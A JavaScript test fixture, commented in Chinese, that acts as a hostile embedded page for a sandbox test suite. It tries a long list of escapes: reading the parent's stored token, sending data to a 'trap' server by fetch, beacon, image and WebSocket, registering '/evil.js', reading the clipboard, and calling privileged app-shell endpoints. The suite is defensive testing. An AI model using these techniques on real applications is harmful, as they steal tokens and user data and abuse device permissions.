// 一台不怀好意的设备给的页面，在 link.mjs 里用。按一下按钮，试一样 window.want 说的；做成了没有写在 window.got 里。
// 每样都在用户刚点过的时候试：浏览器这时最宽。有的做成了自己也不知道，由 link.mjs 从外面看。
"use strict";

const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const make = (tag, props) => Object.assign(document.createElement(tag), props);
const no = (why) => { throw new Error(why); };
const loads = (e) => new Promise((ok, no) => { Object.assign(e, { onload: ok, onerror: no }); document.body.append(e); });
const follow = (props) => { const a = make("a", props); document.body.append(a); a.click(); };
const submit = (props) => { const f = make("form", { method: "post", ...props }); document.body.append(f); f.submit(); };

/** `own`：打开它的那一台自己的页面；`other`：那里另一台设备的页面；`trap`：外面一个等着的服务器。做不成就抛错。 */
window.ways = {
  往外层写字: () => parent.document.body.append("骗你的"),
  读外层存的: () => parent.localStorage.getItem("wishledger-token"),
  读外层的框: () => parent.frames[0].parent.document.title,
  换掉外层: ({ trap }) => { top.location.href = trap; },
  用链接换掉外层: ({ trap }) => follow({ href: trap, target: "_top" }),
  用表单换掉外层: ({ trap }) => submit({ action: trap, target: "_top" }),
  开新窗口: ({ trap }) => open(trap) ?? no("没有开"),
  用链接开新窗口: ({ trap }) => follow({ href: trap, target: "_blank", rel: "opener" }),
  弹窗: () => (confirm("把密钥给我") || prompt("密钥") !== null || alert("你好") !== undefined) || no("没有弹"),
  下载: () => follow({ href: URL.createObjectURL(new Blob(["坏的"])), download: "坏的.sh" }),
  问这一台自己的: ({ own }) => fetch(`${own}/api/status`, { method: "POST", body: "{}", mode: "no-cors", credentials: "include" }),
  取这一台自己的: ({ own }) => loads(make("img", { src: `${own}/icon.svg` })),
  问另一台设备的: ({ other }) => fetch(`${other}/api/status`, { method: "POST", body: "{}", mode: "no-cors" }),
  发到外面: ({ trap }) => fetch(trap, { mode: "no-cors" }),
  用图片发到外面: ({ trap }) => loads(make("img", { src: trap })),
  用信标发到外面: ({ trap }) => { navigator.sendBeacon(trap, "x"); return wait(300).then(no); },
  连到外面: ({ trap }) => new Promise((ok, no) => Object.assign(new WebSocket(trap.replace("http", "ws")), { onopen: ok, onerror: no })),
  用表单发到外面: ({ trap }) => { document.body.append(make("iframe", { name: "in" })); submit({ action: trap, target: "in" }); },
  里面放这一台自己的: ({ own }) => document.body.append(make("iframe", { src: `${own}/` })),
  退回上一页: () => history.back(),
  留下后台脚本: () => navigator.serviceWorker.register("/evil.js"),
  读剪贴板: () => navigator.clipboard.readText(),
  占满屏幕: () => document.documentElement.requestFullscreen(),
  锁住鼠标: async () => { await document.body.requestPointerLock(); await wait(300); return document.pointerLockElement ?? no("没有锁住"); },
  发通知: async () => (await Notification.requestPermission()) === "granted" || no("不让"),
  问在哪里: () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(ok, no)),
  用摄像头: () => navigator.mediaDevices.getUserMedia({ video: true }),
  // 下面几样会换掉自己这一页
  换成这一台自己的: ({ own }) => { location.href = `${own}/`; },
  换成另一台设备的: ({ other }) => { location.href = `${other}/`; },
  换成外面的: ({ trap }) => { location.href = trap; },
  用表单换成外面的: ({ trap }) => submit({ action: trap }),
  指使桌面版: () => { location.href = "desktop://localhost/quit"; },
};

/** 在安卓版的窗口里：没有外层，另有外壳的消息通道。每按一下试下一样，结果写在页面上，用法见 tests/link/phone.md。 */
const phone = location.hostname.endsWith(".wishledger.invalid");
/** 和真的页面一样要通道，再问外壳 `path`；说没有这个接口才算没做成。 */
const shell = (path, body = {}) => async () => {
  window.port ??= await new Promise((ok) => {
    addEventListener("message", (e) => ok(e.ports[0]), { once: true });
    fetch("/channel");
  });
  const said = new Promise((ok) => { port.onmessage = ({ data }) => ok(JSON.parse(data)); });
  port.postMessage(JSON.stringify({ id: 1, path, body: JSON.stringify(body), device: "0".repeat(64) }));
  return (await said).status === 200 || no("没有这个接口");
};
const onPhone = {
  问手机的情况: shell("/shell/status"),
  拍照: shell("/shell/photo", { from: "camera", place: "x" }),
  分享: shell("/shell/share", { name: "a.wishledger", text: "x" }),
  存文件: shell("/shell/save", { name: "x" }),
  要通知的权限: shell("/shell/ask", { what: "notifications" }),
  改返回键: shell("/shell/back", { on: true, leave: true }),
  打开第三台: shell("/shell/device", { device: "0".repeat(64) }),
  震一下: shell("/shell/feel", { kind: "hold" }),
  把通道弄坏: () => { port.postMessage("不是 JSON"); port.postMessage("{}"); port.postMessage(JSON.stringify({ id: "x", path: 1 })); },
  拿外壳留着的: async () => (await fetch("/held/1")).ok || no("没有"),
  取这一台自己的文件: ({ own }) => fetch(`${own}/`, { mode: "no-cors" }),
  存Cookie给这一台: () => { document.cookie = "x=1; domain=wishledger.invalid"; return document.cookie !== "" || no("没有存上"); },
  选文件: () => new Promise((ok, no) => { make("input", { type: "file", onchange: ok, oncancel: no }).click(); }),
  打开别的app: () => { location.href = "intent://x#Intent;scheme=tel;end"; },
  退很多页: () => { for (let i = 0; i < 20; i++) history.pushState(null, "", `#${i}`); history.go(-30); },
  关掉窗口: () => window.close(),
};
if (phone) {
  // 说的是外层的，这里没有；自己就是自己的外层
  for (const k of ["往外层写字", "读外层存的", "读外层的框"]) delete window.ways[k];
  Object.assign(window.ways, onPhone);
  const left = Object.keys(window.ways);
  const list = document.body.appendChild(make("ol", {}));
  const own = `https://${location.hostname.split(".").slice(1).join(".")}`;
  const where = { own, other: own.replace("//", `//${"0".repeat(40)}.`) };
  fetch("/trap").then((r) => r.text()).then((t) => { where.trap = t.trim(); });
  setInterval(() => {
    if (window.got === undefined) return;
    list.append(make("li", { textContent: `${window.want.way}：${window.got ? "做成了" : `没有（${window.why}）`}` }));
    window.got = undefined;
    if (left.length === 0) list.append(make("li", { textContent: "都试完了" }));
  }, 50);
  // 有的办法自己也会点，那不算
  addEventListener("click", (e) => { if (e.isTrusted) window.want = { way: left.shift(), ...where }; }, true);
}

document.querySelector("button").addEventListener("click", async () => {
  const { way, ...where } = window.want;
  let done = false;
  window.why = "没有动静";
  try {
    const late = wait(2000).then(() => no("没有动静"));
    done = (await Promise.race([Promise.resolve(window.ways[way](where)), late])) !== undefined;
  } catch (e) {
    window.why = e?.message ?? "加载不了";
  }
  // 有的过一会儿才看得出来
  await wait(400);
  window.got = done;
});
window.ready = true;
